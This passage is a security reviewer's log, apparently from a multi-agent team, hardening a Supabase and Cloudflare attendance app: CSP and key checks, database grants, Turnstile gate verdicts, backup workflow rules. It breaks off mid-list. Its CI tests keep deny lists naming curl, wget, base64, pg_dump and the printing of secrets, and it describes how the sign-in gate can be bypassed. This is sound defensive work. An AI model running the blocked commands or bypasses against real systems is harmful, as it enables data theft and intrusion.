- `db.attack.test.js` now uses the harness's own identities (`addUser({ jwtEmail, emailVerified })`). My stop-gap `auth.identities` table and `addIdentity` helper are gone.
- `date_locked` was added to the contract codes list.
- No todo markers remain in `db.attack.test.js` or `ci.attack.test.js`.

**What is still open:**
- P2B-04 at setup.
- Manual items from THREAT_MODEL and README F-12/F-14 settings, such as Supabase Auth toggles and repo settings. These can't be checked from the repo.
- F-05's concurrency, which is verified by reading the code only.

**Maintenance note:**
- A supabase-js upgrade may change the two pinned imports. F-07b will then fail, on purpose. Update `SCRIPT_SRC` in `frontend.attack.test.js` together with both CSPs.

## Order S-01 (2026-12-14): project host known, key and CSP-host checks enforced

**F-07c is enforced (P2B-04 closed).**
- In both CSPs (the `index.html` meta tag and `_headers`), every `connect-src` source must be an https or wss URL with no wildcard.
- Each source's host must equal the host of `SUPABASE_URL` in `js/config.js`, so the CSP and the config cannot drift apart.
- A simulation on a repo copy showed it fails when `_headers` keeps the wildcard, and when the meta tag names another project.

**CI-01b is now an allowlist** for `SUPABASE_ANON_KEY`. Accepted:
- the exact placeholder;
- a JWT whose role is `anon`;
- `sb_publishable_` followed by 20 or more URL-safe characters.

Everything else is refused, including `sb_secret_` keys, `service_role` JWTs and `authenticated` JWTs. `SUPABASE_URL` must be the placeholder or `https://<ref>.supabase.co`. The code (comments excluded) must not mention `sb_secret_` or `service_role`.

**CI-01b2 self-check** confirms the allowlist refuses:
- `sb_secret_` keys and `service_role` JWTs;
- `authenticated` and role-less JWTs, and malformed JWTs;
- an empty or too-short publishable key, and keys with leading or trailing whitespace;
- the URL placeholder used as a key, and empty or null values.

**Live values (public by design):** project `vthxvazuzshcetnjihxy.supabase.co` and an `sb_publishable_` key in `js/config.js`. CI-01 confirms that no secret key, non-anon JWT or password-bearing DB URL appears anywhere in the repo.

**Full `npm test`: 365 tests, 365 pass, 0 fail, 0 todo.**

## Order S-02 (2026-12-14): live database review and owner's sign-in checklist

**Live grants** (from the master's MCP output; the fingerprint matches PGlite in all 9 sections):
- anon can run `ping()` only.
- authenticated can SELECT on `profiles` and `status_codes`, run the 11 RPCs plus `private.can_see` and `private.my_id`, and use schema `private`.

These match what the suites test, and are least privilege:
- the two private helpers are there because the RLS policies on `profiles` call them;
- `private` is not exposed through the API (checklist step 6).

### Security advisor verdicts

| # | Advisor item | Verdict | Reason |
|---|---|---|---|
| 1 | INFO `rls_enabled_no_policy` on `private.rate_log`, `public.attendance`, `public.attendance_audit` | **Accept** | No policy means deny-all for API roles. These tables have no grants to anon or authenticated, and are reached only through the RPCs. That is the design (CONTRACT, P-tests). |
| 2 | WARN `anon_security_definer_function_executable`: `public.ping()` | **Fixed (B-02, S-03)** | `ping` reads nothing, so it needs no owner rights. As SECURITY INVOKER, anon runs no definer code at all, and a future edit to `ping` can't grow into an escalation. |
| 3 | WARN `authenticated_security_definer_function_executable`: 11 RPCs | **Accept** | The RPCs are the API. Each one has `search_path=''`, its own role check, `not_registered`/`inactive` for strangers (I-08) and a rate limit, as the DB suites test. Making them invoker would need table grants and RLS for writes, a bigger attack surface. |
| 4 | WARN `auth_leaked_password_protection` disabled | **Accept (not applicable)** | Passwords are never used: the Email provider is turned off (checklist step 1). The check only covers password sign-ups. It will keep showing; do not chase it. |

**Change for Backend (item 2)**, at `supabase/schema.sql:190`, as one line:

```sql
language sql stable security invoker set search_path = '' as $$ select 'ok'::text $$;
```

The only change is `security definer` → `security invoker`. Re-applying the schema is enough, because `create or replace` updates the live function in place.

**Tester:** `tests/db/security.test.js:90` requires every RPC to be SECURITY DEFINER. Exempt `ping` there.

**Proof:** `security/db.attack.test.js` A-01 checks:
- anon's `ping` returns `ok`;
- no function in `public` or `private` that anon can run is SECURITY DEFINER.

A-01 stays a todo until Backend's change lands. Then remove the marker.

### Owner's checklist: Supabase and Google settings before go-live

These are dashboard-only; the MCP and the repo can't set them. Do them in this order.

**1. Supabase › Authentication › Sign In / Providers › Auth Providers**
- **Email:** disable it.
- **Phone:** keep it disabled.
- Every other provider except Google must stay disabled.

**2. Same page › Google:** enabled, with the Client ID and Client Secret from Google Cloud.
- Leave **Skip nonce checks** off.
- Leave **Allow users without an email** off, where it is shown.

**3. Same page › User Signups**
- **Allow anonymous sign-ins:** off. An anonymous user is `authenticated`, so they could call every RPC; today the RPCs answer `not_registered`, so this is defence in depth.
- **Allow manual linking:** off. Linking another identity to an account would undermine F-01's verified-Google-identity rule.
- **Allow new users to sign up:** keep **on**. A new employee's first Google sign-in creates their Auth user. Access is still decided by `profiles` through `link_profile`; turning signups off would lock out new employees, not strangers.

**4. Supabase › Authentication › URL Configuration**
- **Site URL:** `https://ippe-attendance.pages.dev`
- **Redirect URLs:** add exactly these two, with no wildcards:
  - `https://ippe-attendance.pages.dev/`
  - `http://localhost:5173/`

Why exact URLs:
- `js/app.js:45` sends `redirectTo: location.origin + location.pathname`, and the app is served at `/`, so these are the exact strings it sends.
- A wildcard such as `https://*.pages.dev/**` would match every Cloudflare Pages site, including other people's.
- A wildcard such as `https://*.ippe-attendance.pages.dev/**` would match every preview deployment.
- PKCE limits the damage, but there's no reason to allow more.

If the browser lands on the Site URL instead of the page you started on, the entry doesn't match character for character (check the trailing `/`).

After go-live, remove `http://localhost:5173/` (F-12), or do local work in a separate free dev project.

**5. Google Cloud Console › APIs & Services**
- **Credentials › OAuth client (Web):** add `https://vthxvazuzshcetnjihxy.supabase.co/auth/v1/callback` under Authorized redirect URIs, and nothing else.
- **OAuth consent screen › Audience:**
  - If every employee signs in with a company Google Workspace account, choose user type **Internal**. Google then refuses everyone outside the company domain.
  - Otherwise, choose **External** and **Publish app** (status "In production"). In "Testing" mode only listed test users can sign in, at most 100, which is fewer than the 120 employees. With only openid, email and profile scopes, publishing needs no Google verification.

**6. Supabase › Project Settings › Data API › Exposed schemas:** only `public` (plus `graphql_public` if it is listed). Never add `private`; its helpers are meant to be reachable only from inside the RPCs and policies.

**7. Supabase › Database › Extensions:** if `pg_graphql` is enabled and unused, disable it. It offers a second API over the same grants; it is safe today, but it is one surface fewer. This step is optional.

**8. Supabase › Project Settings › Database › SSL Configuration:** turn on **Enforce SSL on incoming connections**. Also keep the database password only in the GitHub `production` environment secret (CONTRACT §12).

**9. Supabase › Authentication › Attack Protection:** leave leaked-password protection as it is (advisor item 4 is not applicable). CAPTCHA is not needed, because Google handles the sign-in.

**10. GitHub repository settings (F-14 / G-19):**
- **Code security:** secret scanning and push protection on.
- **Actions › General:**
  - Workflow permissions: **Read repository contents**;
  - **Allow GitHub Actions to create and approve pull requests:** off;
  - Fork pull request workflows: **Require approval for all outside collaborators**.

**11. After go-live:** sign in once as the first HR to link that profile. Then re-run the Security Advisor and expect only items 1, 3 and 4, all accepted above.

## Order S-03 (2026-12-14): A-01 enforced

- **Advisor item 2 is fixed in the repo:**
  - Backend's B-02 made `ping()` SECURITY INVOKER (`supabase/schema.sql:190`).
  - Tester's T-01 exempts `ping` from the "every RPC is SECURITY DEFINER" check.
  - A-01 is now a hard test, with no todo, so a revert to SECURITY DEFINER, or any new definer function anon can run, fails the build.
- **Full `npm test`:** exit code 0; 366 tests, 366 pass, 0 fail, 0 todo, 0 skipped.
- **Live database:** gets the change when the master re-applies the schema. Afterwards the Security Advisor should show only items 1, 3 and 4, all accepted.

## Order S-04 (revised 2026-12-15): backups run on the owner's PC

**What changed:** the owner chose a PC-based backup, `scripts/backup.ps1`, writing into a Google Drive folder. `.github/workflows/backup.yml` is deleted. The earlier GitHub-backup design, its allowances and its CI-11 checks are withdrawn. The threats are now `THREAT_MODEL.md` 5.14, T-49 to T-54.

**Tests:**
- **CI-02 is strict again:** secrets are allowed only in the two deploy jobs. It still forbids secrets at workflow level.
- **CI-02b is strict again**, in every workflow:
  - no `pg_dump`, `pg_restore`, `\copy`, `export.sql`, `restore.sql`, `backup.ps1`, `upload-artifact`, `actions/cache` or `7z`;
  - no `set -x`, xtrace, env dumps or debug logging;
  - no `echo` or `printf` of a `*DB_URL`, `*PASSPHRASE`, `*TOKEN`, `*PASSWORD` or `*ACCOUNT_ID`.
- **CI-11a–g are removed**, with their helpers.
- **CI-12 (new):** `scripts/backup.ps1` never prints or logs the DB URL, has no implicit output of it, and never puts it on a `pg_dump`, `pg_restore`, `psql` or `Start-Process` line. It has no transcript or trace, sets the libpq `PG*` variables and clears them afterwards, and `.gitignore` ignores `.env`.
- **CI-12b (new self-check)** proves CI-12 catches each of these:
  - a `Write-Host` of the URL;
  - a `Write-Output` of the password;
  - `--dbname=$dbUrl` on the `pg_dump` line;
  - `Start-Transcript`;
  - libpq variables that are never cleared;
  - a `.gitignore` without `.env`.
- **B-01 to B-03 stay.** `backup_reader` is still in the schema, and it is the role the PC backup should use.

**Review of `scripts/backup.ps1`:** sound.
- The URL is read from `.env` only, and split into `PGUSER`, `PGPASSWORD` and the other libpq variables for the `pg_dump` call, then cleared.
- `pg_dump` and `pg_restore` errors go to `$null`. The failure note holds no connection details.
- The dump is written as `.partial`, checked with `pg_restore -l` for all four tables, then renamed.
- Pruning touches only files named `attendance-YYYY-MM-DD.dump`.
- It has a self-test of the pruning rule.

**Owner actions:**
- Put **`backup_reader`'s** connection string in `.env`, not `postgres`'s.
- Turn on 2-step verification for the Google account that holds the folder, and share the folder with nobody.
- Use BitLocker or Device encryption on the PC.
- Check weekly for a new dump; run a restore drill each quarter.

**Not mine; for the master:**
- `docs/CONTRACT.md` §13 still describes `.github/workflows/backup.yml` and the CSV export.
- `scripts/backup/export.sql` and `scripts/backup/restore.sql` remain, while the PC script uses `pg_dump`/`pg_restore`.
- Decide whether they stay, for example as the restore path.

## Order S-05 (2026-12-15): the Turnstile gate (F-03)

*The quota row, the `gate.js` failure row and owner steps 3 and 4 below are superseded by S-06: the gate now fails open.*

**What the gate is, plainly: a UI gate only, not access control.** Supabase's Google authorize URL
(`<project>.supabase.co/auth/v1/authorize?provider=google`) is public. Nothing on the server checks that `/api/verify`
ran before a sign-in. A script, or a person who enables the button in DevTools, skips both the page and the check.
A 200 from `/api/verify` proves only this: some browser solved a challenge for this site key in the last few minutes,
and nobody had spent that token yet. It is not tied to the Google account, the Supabase session or the next request.
Access control is unchanged: a Google-verified email must match a profile, and RLS plus the RPCs decide what it sees.
The gate deters casual bots on the sign-in page. Do not count it as a control anywhere else.

### Verdicts

| Area | Verdict |
|---|---|
| `verify.js` method | OK. Non-POST is 405, and that includes OPTIONS. No CORS headers are sent, so a cross-site JSON POST fails its preflight. |
| `verify.js` Origin | OK as anti-CSRF. A missing or foreign Origin is 403 before any Cloudflare call. A non-browser client can forge Origin, so this is not authentication. |
| `verify.js` size | OK. The body is streamed, with a 4 KB cap whatever Content-Length says, and the token is capped at 2048 characters. |
| `verify.js` secret | OK. The secret comes from `env.TURNSTILE_SECRET` and goes only in the HTTPS form body to siteverify. It is never logged or returned. A missing secret is 500 (fail closed). |
| `verify.js` errors | OK, fail closed. A timeout (5 s), a network error or an answer that is not JSON is 502. Only `success === true` passes. Response bodies are generic `{ok}`. |
| `verify.js` hostname/action | Low, accepted. Siteverify's `hostname` is not compared. The site key's domain list in the Turnstile dashboard is the control (owner step 2 below). |
| `verify.js` quota (**Medium**) | No rate limit. Forged-Origin POSTs still count as Function invocations (free plan: 100,000 a day). Once the quota is spent, `/api/verify` fails and the gate fails closed: **no new sign-ins until the daily reset.** Existing sessions keep working. See owner steps 3 and 4. |
| `gate.js` loading | OK. A constant URL is added with `createElement('script')`: no inline script and no `eval`. The `onload` callback is a fixed global name. No SRI is possible because Cloudflare serves `api.js` unversioned, by design. |
| `gate.js` failures | OK, all fail closed: script blocked, `render` throws (DOM clobbering of `window.turnstile` lands here), error, expiry, no token, network error, 403 or any other status. Each one locks the button with fixed `textContent` text. The widget resets after every verify, so each token is spent once. |
| `gate.js` switch | `TURNSTILE_SITE_KEY = ''` turns the gate off. It is a static file, so only a deploy changes it. This is also the owner's emergency switch if the quota DoS happens. |
| CSP `script-src` | OK. The exact file `https://challenges.cloudflare.com/turnstile/v0/api.js` is listed, not the host. CSP ignores the query string. Cloudflare already serves the whole site, so `api.js` running with page privileges adds no new trusted party. |
| CSP `frame-src` | OK. Only `https://challenges.cloudflare.com` is allowed. The iframe is cross-origin, so it cannot read the page. There is no `child-src`. |
| CSP `connect-src 'self'` | OK. Same origin serves only the static files, which are public anyway, and `/api/verify`, which stores nothing and logs no bodies. So `'self'` opens no new read or exfiltration channel, **as long as `functions/` stays this one file** (CI-13). An exact path (`https://<host>/api/verify`) would be narrower, but the host differs between `*.pages.dev` and a custom domain, so `'self'` is the practical choice. |

### Tests changed (security/ only)
- **F-07b** is re-pinned: `script-src` is exactly `'self'`, the `@supabase/` path, the two pinned jsDelivr files and the Turnstile `api.js`.
- **F-07b2** now also rejects the bare `challenges.cloudflare.com` host, `/turnstile/`, `/turnstile/v0/`, `*.cloudflare.com` and `http:`.
- **F-07c** is re-pinned for both CSPs: `connect-src` is `'self'` exactly once, plus https/wss sources on the `SUPABASE_URL` host only, with no wildcard.
- **F-07g** (new): `frame-src` is exactly `https://challenges.cloudflare.com`, and there is no `child-src`.
- F-07f is unchanged: the two CSPs must stay identical apart from `frame-ancestors`.
- **CI-13** (new): `functions/` holds only `api/verify.js`, and there is no `_worker.js` or `_routes.json` anywhere. Every file in `functions/` is a public route, and a `_middleware.js` runs on all of them.
- **CI-01** now also flags any real Turnstile key (`0x4AAAAAAA…`) outside the `TURNSTILE_SITE_KEY` line of `js/config.js`. It also ignores fake DB URLs on reserved hosts (`*.example`, `.test`, `.invalid`, `localhost`, `example.com`), which `backup.ps1`'s self-test now uses.
- **CI-01d** (todo): `.gitignore` must list `.dev.vars`, where `wrangler pages dev` reads `TURNSTILE_SECRET`.
- **F-10** (todo until go-live): `TURNSTILE_SITE_KEY` is a real key or `''`, never one of Cloudflare's dummy keys. **F-10b** checks that the dummy-key pattern works.
- **CI-12 and CI-12b** were updated for the refactored `backup.ps1`. The script's own `Export-Backup` function is not an output cmdlet (only `Export-Csv` and `Export-Clixml` are), and the mutations now anchor on `$pg = Get-PgEnv $dbUrl` and the `psql` call. All six mutations are still caught.

### Fix to route
- **`.gitignore`**: add the line `.dev.vars`. This clears CI-01d.

### Owner steps
1. In Pages > Settings > Variables, add `TURNSTILE_SECRET` as an **encrypted secret** for Production only, then replace the dummy `TURNSTILE_SITE_KEY` in `js/config.js` (F-10).
2. In the Turnstile widget settings, list only the production hostname(s).
3. If the site uses a custom domain on a Cloudflare zone, add a WAF rate-limiting rule for `/api/verify` (for example 20 requests a minute per IP). This cannot be done for a bare `*.pages.dev` address.
4. If sign-in breaks with "security check unavailable" and Pages shows the Functions quota is used up, set `TURNSTILE_SITE_KEY = ''` and redeploy, then revert after the daily reset.

### Not checked
- No live browser run with this CSP. If Cloudflare's `api.js` ever loads a second script from another path, the widget will fail with a CSP violation. Then widen the entry to `/turnstile/v0/`, never to the bare host.
- That `wrangler pages deploy _site` uploads the root `functions/` folder (it reads `functions/` from the working directory, not from `_site`) was not confirmed by a real deploy.
- Whether Supabase Auth's own CAPTCHA setting can protect the Google OAuth flow server-side.

## Order S-06 (2026-12-15): the fail-open gate (F-04) and final checks

### Verdicts
- **Fail-open adds nothing an attacker lacked.** Supabase's Google authorize URL was always callable directly, and anyone can already block `challenges.cloudflare.com` or enable the button in DevTools. Fail-open changes only *when* a real user skips the check. No data, role or RPC becomes reachable that was not before. The master's trade-off is accepted.
- **T-56 is mitigated (Medium → Low).** A spent Functions quota, a 5xx, a 429, a missing secret, a timeout (8 s) or no network now all mean *proceed*. Only a 403 refuses (`verdict(status)` in `js/gate-verdict.js`). Flooding `/api/verify` can no longer lock staff out. The emergency off switch `TURNSTILE_SITE_KEY = ''` stays, and is what `js/config.js` ships today.
- **The one way left to lock staff out is a 403 that is not ours.** A Cloudflare WAF, Bot Fight or "Under Attack" rule that blocks `/api/verify` with 403 would read as "refused". If a rate-limit rule is ever added, keep its response at 429 (Cloudflare's default).
- **The widget's error callback still locks the button** (Frontend's choice). A Turnstile hostname mismatch therefore locks everyone out on every reload, even with the script reachable. This is availability, not security. The README line needs the wording fix below.
- **`js/gate-verdict.js` loads under the current CSP:** it is a same-origin module, `script-src 'self'` allows it, and `ci-deploy` copies all of `js/`. F-07b is unchanged.
- **The `gate.js` rest is sound.** `skipped` stays set for the page's life, so a late `api.js` load cannot re-arm the gate halfway through a sign-in. The response body is no longer parsed. Error text still goes through `textContent`.
- **README:** the Turnstile steps (encrypted Production secret, hostname-only widget, fail-open, `''` off switch) and the backup advice (`backup_reader`, 32+ letters-and-digits password, delete the SQL snippet, unencrypted zip, private Drive folder plus 2-step verification) match the code and these verdicts.

### Test changes
- **F-10** is now a real test: `TURNSTILE_SITE_KEY` must be `''` or a real-shaped `0x…` key, never a Cloudflare dummy key (`1x`/`2x`/`3x` + 20 zeros + 2 letters). **F-10b** checks the same rule against the dummy keys, a real-shaped key, `''` and four bad values.
- **CI-01d** is now a real test: `.gitignore` must list `.dev.vars`.
- **CI-12** now also requires `PGSSLMODE = 'require'`.
- **CI-12b** plants only psql mistakes: `--dbname=URL`, `-d URL`, the URL as the first argument, and a literal `postgresql://` string on the `& psql` line. It also plants TLS downgraded to `prefer`, besides the earlier print, transcript, env-not-cleared and `.env` mutations. Each must apply and be caught.

### To route
- **README, Turnstile step 5:** replace the first sentence with: "If the check cannot load, or our check or Cloudflare stops answering, sign-in still works, because the check fails open. If the widget itself shows an error on every try (for example, the hostname in step 1 is wrong), switch the check off as below and fix the widget."
- **README, Turnstile step 1:** add: "If you later use your own domain, add it to the widget's hostnames too."

### Not checked
- No live browser run of the widget or of the fail-open paths.
- What status Cloudflare returns once the Functions quota is spent. Anything but 403 is safe.
- Whether Supabase logs the `alter role … password` statement from the SQL Editor.

## Order S-07 (2026-12-15): the sign-out timer

**Plainly: both limits are client-side only.** The 15-minute idle sign-out and the 8-hour cap run in the browser. Nothing on the Supabase server enforces them. Supabase's server-side "time-box user sessions" and "inactivity timeout" are Pro-plan features. The sessions guide says, under *Limiting session lifetime and number of allowed sessions per user*: "This feature is only available on Pro Plans and up." (https://supabase.com/docs/guides/auth/sessions). On the free plan, a refresh token keeps working until it is revoked. The timer protects an **unattended PC**. It does not stop the signed-in user, or anyone holding their refresh token.

### Verdicts
- **What a timeout ends.** `endSession()` hides the app, calls `sb.auth.signOut({ scope: 'local' })` and then reloads in `finally`.
  - For `local`, supabase-js removes the stored session, and "the client makes a best-effort request to revoke the refresh token on the server" (https://supabase.com/docs/reference/javascript/auth-signout). That request is `POST /logout?scope=local` (auth-js `GoTrueAdminApi.signOut`).
  - On success, "all refresh tokens … related to the affected sessions are destroyed" (https://supabase.com/docs/guides/auth/signout). On failure the client is still signed out locally, and the server may keep the refresh token until it expires.
  - **The access token is not revoked:** "Access Tokens of revoked sessions remain valid until their expiry time" (same page). The default lifetime is 1 hour. So a token copied before the timeout works for up to an hour. That is acceptable for this app.
  - `local` is the right scope: `global` would also sign the person out on their other devices.
- **What survives the reload.** Everything is in **sessionStorage**, per tab, gone when the browser closes:
  - the auth session is removed by `signOut`;
  - `ippe.signedInAt` is deleted in `finish()`;
  - `ippe.signedOutWhy` holds one word (`idle`, `max` or `other`) and is deleted once shown;
  - `theme` remains.
  No attendance data is stored. The reload drops every in-memory copy.
- **Extending the limits.** The user can rewrite `ippe.signedInAt` (future times are refused; a recent past time resets the 8 h cap). A reload also restarts the idle clock. A same-origin `BroadcastChannel('ippe-session')` message `{type:'active'}` resets idle in other tabs; `{type:'out'}` can only sign out, and its reason goes through the `WHY` allowlist and `textContent`.
  - None of this matters. Only same-origin script can post to the channel, and this origin serves only our files. A script running there could read the session token anyway. The person who can edit sessionStorage is the signed-in user, who could simply keep using the app. The limits guard against walking away, not against the user.
- **CSP.** The panel is a static `<dialog>` in `index.html`, filled only through `textContent`. It has no inline style or script, and `session.js` uses no `innerHTML` or `.style` (F-11, and the existing inline-style checks).
- **Unsaved marks (Low).** On a timeout, `mark.js` no longer blocks unload (`ending`), so unsaved picks on Mark are lost. The idle case needs 14 minutes without touching the page, then the 60-second warning. The cap gives a 5-minute warning. Nothing partial is written, so there is no integrity damage; the supervisor re-marks. Accepted.
- **Timing.** Clocks compare `Date.now()`, so a sleeping laptop signs out on wake, and the waking event cannot rescue the session. A hidden background tab may be throttled to about 1 check a minute, and it checks again when it becomes visible.

### Tests
- **F-11 (new):** a timeout's `endSession` calls `sb.auth.signOut(...)` and then `location.reload()` in `finally`; `session.start` is wired to it; every non-manual end calls `onEnd`; and `session.js` stays CSP-clean. The timer values are already pinned by Frontend's `tests/session.test.js` S-01 (15 min, 60 s, 8 h, 5 min), so I did not duplicate them.
- **CI-12:** now flags *every* `PGSSLMODE` assignment that is not `'require'`, not just the first.
- **CI-12b:** the TLS mutation now replaces every occurrence. A new mutation adds a second, weaker `$pg.PGSSLMODE = 'disable'` after a correct one, and must be caught.

### To route
- None required.
- Optional, for the owner: if a hard server-side limit is ever needed, Supabase Pro's time-box and inactivity settings enforce it on the refresh token.

### Not checked
- No live browser run of the panel, the cross-tab sign-out or the throttled background tab.
- I read the `_signOut` source in auth-js only partly; the docs quoted above are the basis.

## Order S-08 (2026-12-15, re-scoped): daily encrypted backup in a private GitHub repo

R2 is dropped, and this replaces the R2 version of S-08. The job lives in the private repo `ippe-attendance-backups`, built from the template `scripts/backup/backup-repo-workflow.yml`. The public repo keeps no backup workflow and no DB secret. Threats are T-63 to T-74 in THREAT_MODEL 5.17.

### Verdicts
- **Code pin: a full SHA, bumped deliberately (agrees with the master; T-66).** With `main`, any compromise of the public repo would run with `SUPABASE_BACKUP_DB_URL` the next day: every employee row, plus the token reach below. With a SHA, nothing new runs until the owner bumps it, after reviewing `git diff <old>..<new> -- scripts/backup package.json package-lock.json`. The template's first step refuses any `CODE_REF` that is not 40 hex characters, and CI-14 enforces that.
- **`GITHUB_TOKEN` (`contents: write`): acceptable (T-65).**
  - It can create and delete releases and tags, and push commits, but not workflow files; it reaches the private repo only.
  - Only the `gh` steps hold it.
  - Residual: code in the export step shares the runner VM and could capture the token through `$GITHUB_PATH`, `$GITHUB_ENV` or sudo, then delete or forge backups. The SHA pin, an offline monthly copy and a restore confirmation cover that.
- **The template (landed): sound, with one finding.**
  - Triggers are schedule plus dispatch with no inputs, and `permissions` is exactly `contents: write`.
  - Actions are only GitHub's checkout and setup-node, SHA-pinned.
  - The code checkout is pinned and uses `persist-credentials: false`.
  - The DB URL reaches only the export step, and the token only the `gh` step.
  - Releases are created only for the one `ippe-attendance-YYYY-MM-DD.bin` (its name is checked against a regex).
  - Deletes happen only for tags matching `^daily-YYYY-MM-DD$` or `^monthly-YYYY-MM$`, and only after the create succeeded.
  - `gh api` makes one GET of `repos/$REPO/releases`, and no artifacts or cache are used.
  - **Finding:** `npm ci --omit=dev` runs inside the step that holds the DB URL, without `--ignore-scripts` (CI-14c, todo).
- **Scripts (v2 landed: `export.mjs`, `lib.mjs`, `seal.mjs`, `keygen.mjs`, `restore.mjs`): sound, and CI-15 passes.**
  - Export reads `BACKUP_DB_URL` and checks the public key (RSA ≥4096). It writes one `.bin` with `wx`, so plaintext never touches the disk, and prints only `failLine()` (step and code).
  - The seal uses AES-256-GCM, with the header as AAD (my earlier recommendation is adopted) and a 512 MiB gunzip cap.
  - Restore decrypts and checks the file before it connects, writes nothing, and asks for the passphrase and DB password without echo.
  - Keygen refuses an output folder inside the repo, never overwrites, and asks for the passphrase twice.
  - **Findings, routed below:**
    - the PKCS#8 key file uses PBKDF2-SHA256 with only **2048 iterations** (measured), so keygen's 12-character minimum is too low;
    - `VERSION.txt` records `GITHUB_SHA`, which in the private repo is the wrong commit;
    - restore has no typed confirmation.
- **TLS:** unchanged. `ssl: 'require'` does not verify the certificate; it is a `shortcut:` in lib.mjs (T-74).
- **`postgres` supply chain:** unchanged and accepted: exact pin, sha512, zero dependencies, no install script, registry-signed. The lockfile is now also pinned by `CODE_REF`.
- **Accounts (master's fact):** the backup repo is in the separate HR account, and the code stays under iamh2s. Endorsed (T-67):
  - a takeover of the code account can't read the backups, and the SHA pin stops it changing what the job runs;
  - the job checks out the public code repo with its own token and `persist-credentials: false`.
  README, CONTRACT and tests must not name that account; I checked, and none do.
- **The master's crypto and key-file rulings:**
  1. **PBKDF2 rounds:** confirmed at 2048, measured with `openssl asn1parse` on a Node-made key: PBES2, PBKDF2-HMAC-SHA256, 2048 (0x800), AES-256-CBC. **16 characters is enough** if the password manager generates them: about 95 bits, plus about 11 from the KDF. No stronger wrapper is needed, but the README must say to generate it, not choose it. This overrides my earlier "20".
  2. **Header as AAD:** agreed, and already in `seal.mjs`. Encrypt calls `setAAD(magic‖version‖length‖wrapped key‖IV)`, and decrypt calls `setAAD(file[0..tag))`, so a swapped wrapped key or IV fails the tag.
  3. **Key location:** agreed. Home folder by default, the repo refused, and `.gitignore` names the file. The new test CI-01e covers it. Make sure the name in `.gitignore` is the one keygen actually writes: today keygen writes `backup-private-key.pem`, not `ippe-backup-private-key.pem`. CI-01e reads the name from keygen, so a mismatch shows up.
- **README (landed): right design, but the runbook has gaps.** They are in "To route".
- **The public `backup.yml` (R2) is gone**, so CI-02d passes.

### Test changes (security/ci.attack.test.js, security/db.attack.test.js)
- **CI-02:** strict again, with the R2 exemption removed. Only the two deploy jobs hold secrets.
- **CI-02b:** strict for every workflow: no tracing, printed secrets, artifacts or cache. None may mention `pg_dump`, `COPY`, `scripts/backup`, `aws`, `put-object`, `rclone`, `gh release` or `SUPABASE_BACKUP_DB_URL`.
- **CI-02c:** jobs with secrets still need `environment:`. The README may say "New repository secret" only in the private backup repo's steps.
- **CI-02d (new):** no file in `.github/workflows` mentions `SUPABASE_BACKUP_DB_URL` or `export.mjs`.
- **CI-14 (rewritten), on the template.** It reports todo while the template is missing. It checks:
  - triggers are schedule plus dispatch with no inputs;
  - permissions are exactly `contents: write`;
  - one job, on a GitHub-hosted ubuntu runner, with no `always()` or `continue-on-error`;
  - actions are only checkout and setup-node, pinned to 40 hex characters;
  - every checkout uses `persist-credentials: false`;
  - the code checkout pulls `iamh2s/IPPE-ATTENTANCE-MANAGEMENT` into `code/` at a literal SHA, or at `env.X` that an earlier step checks with `=~ ^[0-9a-f]{40}$` and `exit 1`;
  - no secret at workflow or job level, and the only secret is `SUPABASE_BACKUP_DB_URL`, so the token must be `github.token`;
  - the DB URL only in a step that runs `code/scripts/backup/export.mjs` and nothing else, with no npm there;
  - the token only in `gh release` steps, with no node or npm;
  - `gh` limited to `release create|upload|delete|list|view`, plus `api` for a GET of `repos/$X/releases` only;
  - release create and delete only on `daily-` or `monthly-` tags (literal, or a variable guarded by `=~ ^(daily|monthly)`);
  - assets only `.bin`, following variable copies;
  - no `--notes-file`;
  - `npm ci --omit=dev --ignore-scripts`;
  - none of: curl, wget, cat, head, tail, base64, openssl, tee, psql, pg_dump, `git push`, artifacts, cache, step summary, or writes to `$GITHUB_OUTPUT`, `$GITHUB_ENV` or `$GITHUB_PATH`.

  It passes on the landed template, apart from the npm finding, which is split out as CI-14c.
- **CI-14b (rewritten):** a reference job plus **38 mutations**, each of which must be caught. Examples: a push or pull_request trigger, `write-all`, a job-level `id-token`, a ref of `main` or a short SHA, a ref from an unchecked env variable, a PAT, a CSV asset, a `public-` tag, an unguarded delete, `gh api -X DELETE`, `gh repo delete`, notes from a file, `if: always()`, and npm in the DB step.
- **CI-14c (todo, routed):** install in a step of its own with `--ignore-scripts`.
- **CI-01:** two false positives fixed, both found in `tests/db/backup.test.js`.
  - A private key now needs a header, a base64 body and a footer, so a test that only names the header is no longer flagged.
  - Loopback hosts (`127.x`, `[::1]`) in fake DB URLs are skipped.
- **CI-01e (new):** no `.pem`, `.key`, `.p12` or `.pfx` file in the repo except the public key, which must really be a `PUBLIC KEY`. `.gitignore` must name the private-key file that keygen writes (todo until it does).
- **CI-01e2 (new):** a self-check. The pattern catches a real Node-made encrypted key, LF or CRLF, but not a bare header in a regex.
- **CI-15:** now also covers `seal.mjs`, and runs for real now that keygen has landed. Two false positives are fixed:
  - a logged file path (an identifier defined by `join`, `resolve` or `fileURLToPath`) no longer counts as a secret;
  - a PKCS#8 key file's `cipher: 'aes-256-cbc'` no longer counts as the data cipher, because only `createCipheriv` arguments are checked.
- **CI-15b:** 21 mutations, two of them new: a passphrase logged by keygen, and seal writing plaintext.
- **db.attack B tests:** the wording now says the private-repo backup.
- **The R2 contract** (old CI-14 to CI-14c and `isR2Secret`) is deleted. CI-12 and CI-12b stay removed.

### To route
1. **DevOps, the template's "Export and encrypt" step** (clears CI-14c). Move the install into its own step before it, with no secret:
   ```yaml
         - name: Install packages
           working-directory: code
           run: npm ci --omit=dev --ignore-scripts
   ```
   Then delete the line `(cd "$GITHUB_WORKSPACE/code" && npm ci --omit=dev)` from the export step.
2. **Backend, `keygen.mjs`** (master already routed): raise the minimum to 16, and default the private key to the home folder. Its file name must match the `.gitignore` entry (CI-01e todo until it does). The prompt should say "generate it with your password manager".
3. **Backend, `seal.mjs` `versionText`:** record the code commit, not the private repo's. Use `process.env.CODE_REF ?? process.env.GITHUB_SHA`; the template already sets `CODE_REF` at job level. Also update the comment at lines 12-13, which still says "R2".
4. **Backend, `restore.mjs`:** before `runRestore`, print the backup's `created_utc`, the manifest's row counts and the HR emails, then require typing `yes` (T-73, forged or wrong file).
5. **Template, optional (T-70):** make `monthly-$month` on the first successful run of the month, not only on day 01. For example, create it when `gh release view "monthly-$month"` fails.
6. **README:**
   - **Step 3** is refused as written: keygen will not write inside the project folder. Use `node scripts/backup/keygen.mjs D:\backup-keys`, or any folder outside the project. Then commit and push `scripts/backup/backup-public-key.pem`, and fill `CODE_REF` with a commit that contains it. So step 3 must come before step 2.
   - **Restore:**
